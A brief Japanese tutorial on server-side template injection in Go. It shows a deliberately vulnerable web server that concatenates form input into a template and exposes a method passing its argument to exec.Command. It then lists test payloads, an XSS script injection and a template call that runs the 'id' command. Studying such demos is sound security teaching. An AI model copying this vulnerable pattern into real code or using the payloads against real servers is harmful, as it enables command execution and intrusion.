# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（go Template)

```
package main

import (
  "html/template"
  "net/http"
  "os/exec"
)

type Person string

func (p Person) Secret (test string) string {
	out, _ := exec.Command(test).CombinedOutput()
	return string(out)
}

func (p Person) Label (test string) string {
	return "This is " + string(test)
}

func handler(w http.ResponseWriter, r *http.Request) {
  //var name = ""
  r.ParseForm()                     // Parses the request body
  x := r.Form.Get("name")

  var tmpl = `<!DOCTYPE html><html><body>
<form action="/" method="post">
    First name:<br>
<input type="text" name="name" value="">
<input type="submit" value="Submit">
</form><p>` + x + ` </p></body></html>`

  t := template.New("main") //name of the template is main
  t, _ = t.Parse(tmpl) // parsing of template string
  t.Execute(w, Person("Gus"))
}

func main() {
  server := http.Server{
    Addr: "0.0.0.0:5090",
  }
  http.HandleFunc("/", handler)
  server.ListenAndServe()
}
```

## 攻撃する方法 XSSだけ？

`{{printf "ssti" }}`

`{{printf "%s" "ssti" }}`

`{{define "T1"}}<script>alert(1)</script>{{end}} {{template "T1"}}`

### テンプレートがOSコマンド実行してる

`{{.Secret "id"}}`


## 参考
